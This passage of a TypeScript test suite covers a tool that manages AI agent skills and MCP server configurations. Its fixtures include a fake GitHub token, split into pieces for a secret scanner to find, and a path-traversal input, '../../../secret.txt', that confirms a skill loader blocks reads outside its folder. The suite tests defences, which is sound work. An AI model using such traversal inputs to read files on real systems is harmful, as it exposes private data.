      { path: 'scripts/key.py', data: Buffer.from(`TOKEN = "${'gh' + 'p_' + 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8'}"\n`), executable: false },
      { path: 'scripts/ok.sh', data: Buffer.from('echo hello\nls -la\n'), executable: true },
    ];
    const found = checkSkillFiles('demo', files);
    expect(found.map((f) => `${f.file}:${f.line}`)).toEqual(['SKILL.md:4', 'scripts/key.py:1']);
    expect(found[0].what).toMatch(/Command guard/);
    expect(found[1].what).toMatch(/GitHub/);
  });
});

describe('MCP server entries per engine', () => {
  const pg = resolveServer(catalogEntry('mcp-postgres')!.mcp!);
  const gh = resolveServer(catalogEntry('mcp-github')!.mcp!);

  it('writes OpenCode 1 and 2 shapes, with variables by name only', () => {
    expect(opencodeEntry(pg, 1)).toEqual({ type: 'local', command: ['uvx', 'postgres-mcp', '--access-mode=restricted'], environment: { DATABASE_URI: '{env:DATABASE_URI}' }, enabled: true });
    expect(opencodeEntry(gh, 2)).toEqual({ type: 'remote', url: 'https://api.githubcopilot.com/mcp/readonly', headers: { 'X-MCP-Toolsets': 'repos,issues,pull_requests' } });
    expect(claudeEntry(pg)).toEqual({ type: 'stdio', command: 'uvx', args: ['postgres-mcp', '--access-mode=restricted'], env: { DATABASE_URI: '${DATABASE_URI}' } });
    const toml = parseToml(codexTable(gh)) as { mcp_servers: Record<string, { url: string; http_headers: Record<string, string> }> };
    expect(toml.mcp_servers.github.http_headers['X-MCP-Toolsets']).toBe('repos,issues,pull_requests');
    expect((parseToml(codexTable(pg)) as { mcp_servers: { postgres: { env_vars: string[] } } }).mcp_servers.postgres.env_vars).toEqual(['DATABASE_URI']);
  });

  it('edits opencode.jsonc without losing comments, never twice, and removes again', async () => {
    const dir = temp();
    writeFileSync(path.join(dir, 'opencode.jsonc'), '{\n  // my comment\n  "model": "x/y",\n}\n');
    expect((await addToOpencode(gh, dir, 1)).state).toBe('added');
    expect((await addToOpencode(gh, dir, 1)).state).toBe('present');
    const text = readFileSync(path.join(dir, 'opencode.jsonc'), 'utf8');
    expect(text).toContain('// my comment');
    expect(text).toContain('"github"');
    expect(await removeFromOpencode('github', dir, 1)).toBe(true);
    expect(readFileSync(path.join(dir, 'opencode.jsonc'), 'utf8')).not.toContain('github');
    expect(readdirSync(dir)).toEqual(['opencode.jsonc']);
  });

  it('uses OpenCode 2’s mcp.servers when the file already does', async () => {
    const dir = temp();
    writeFileSync(path.join(dir, 'opencode.json'), JSON.stringify({ mcp: { servers: { mine: { type: 'local', command: ['x'] } } } }));
    await addToOpencode(pg, dir, 1);
    const doc = JSON.parse(readFileSync(path.join(dir, 'opencode.json'), 'utf8'));
    expect(Object.keys(doc.mcp.servers)).toEqual(['mine', 'postgres']);
  });
});

describe('skills for Direct BYOK and Copilot', () => {
  it('lists installed skills in the prompt and reads them only inside their folder', async () => {
    const home = temp();
    const dir = path.join(home, '.agents', 'skills', 'demo');
    mkdirSync(path.join(dir, 'refs'), { recursive: true });
    writeFileSync(path.join(dir, 'SKILL.md'), '---\nname: demo\ndescription: Does demos\n---\nStep one.\n');
    writeFileSync(path.join(dir, 'refs', 'a.md'), 'reference');
    writeFileSync(path.join(home, 'secret.txt'), 'nope');
    const loader = new SkillLoader(() => home, () => undefined, 0);
    expect(await loader.prompt()).toContain('- demo: Does demos');
    expect(await loader.prompt()).toContain(SKILL_TOOL_EXPOSED);
    expect(loader.any).toBe(true);
    const md = await loader.call({ name: 'demo' });
    expect(md.text).toContain('Step one.');
    expect(md.text).toContain('- refs/a.md');
    expect((await loader.call({ name: 'demo', file: 'refs/a.md' })).text).toBe('reference');
    expect((await loader.call({ name: 'demo', file: '../../../secret.txt' })).isError).toBe(true);
    expect((await loader.call({ name: 'nope' })).isError).toBe(true);
    expect(await new SkillLoader(() => temp(), () => undefined, 0).prompt()).toBeUndefined();
  });
});

describe('catalog requests', () => {
  it('opens a pre-filled issue form, nothing else', () => {
    const url = new URL(catalogRequestUrl('rohit-chandra/openhub', { name: ' k8s  helper ', link: 'https://github.com/x/y', purpose: 'Debug pods', engines: 'Claude Code' }));
    expect(url.origin + url.pathname).toBe('https://github.com/rohit-chandra/openhub/issues/new');
    expect(url.searchParams.get('template')).toBe(CATALOG_REQUEST_TEMPLATE);
    expect(url.searchParams.get('title')).toBe('Catalog request: k8s helper');
    expect(url.searchParams.get('link')).toBe('https://github.com/x/y');
    expect(url.searchParams.get('purpose')).toBe('Debug pods');
    expect(url.searchParams.get('engines')).toBe('Claude Code');
    expect(catalogRequestUrl('a/b', { name: 'x', link: '', purpose: 'p'.repeat(20000), engines: '' }).length).toBeLessThanOrEqual(7000);
  });

  it('matches the issue form in .github/ISSUE_TEMPLATE', () => {
    const form = readFileSync(path.join('.github', 'ISSUE_TEMPLATE', CATALOG_REQUEST_TEMPLATE), 'utf8');
    for (const id of ['name', 'link', 'purpose', 'engines']) expect(form).toContain(`id: ${id}`);
    expect(form).toContain('catalog-request');
  });
});
